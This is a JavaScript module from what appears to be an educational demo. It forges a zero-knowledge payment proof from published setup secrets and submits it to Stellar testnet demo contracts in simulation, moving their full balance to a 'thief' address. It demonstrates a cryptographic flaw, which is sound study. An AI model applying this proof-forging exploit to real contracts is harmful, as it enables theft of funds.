// The forged payment: a thief, one of the two demo contracts, and a proof of something untrue.
// The page and the CLI both run this. It only simulates, so nothing is sent and nothing is spent.
import { forge } from './curve.js';
import { i128, payeeField, simulate, val } from './simulate.js';

export const xlm = (stroops) => (Number(stroops / 100_000n) / 100).toLocaleString('en-US');

/** Tries to send everything the contract holds to the thief. */
export async function attack(demo, app) {
  const { network, thief, token, secret } = demo, ask = (...a) => simulate(network, thief, ...a);
  const commitment = BigInt(app.commitment);
  const reads = await Promise.all([ask(token, 'balance', [val.address(app.contract)]), ask(app.contract, 'spent', [val.u256(commitment)])]);
  if (reads.some((r) => !r.ok)) throw new Error('Stellar testnet no longer has this contract. Testnet is wiped from time to time.');
  const [held, spent] = reads.map((r) => i128(r.result));
  // The secret is public, so anyone can really empty the BN254 copy. Say so instead of failing.
  if (!held) return { paid: true, emptied: true, amount: BigInt(app.stolen ?? 0) };
  const keys = { ...Object.fromEntries(['alpha', 'beta', 'gamma', 'delta'].map((k) => [k, BigInt(secret[k])])), ic: secret.ic.map(BigInt) };
  const proof = forge(app.curve, keys, [commitment, await payeeField(thief), held, spent]);
  const r = await ask(app.contract, 'pay', [val.u256(commitment), val.address(thief), val.i128(held), val.bytesMap(proof)]);
  if (!r.ok && r.code !== 2) throw new Error(`Stellar testnet answered something unexpected: ${r.error.split('\n')[0]}`);
  return { paid: r.ok, amount: held, ledger: r.ledger, proof };
}
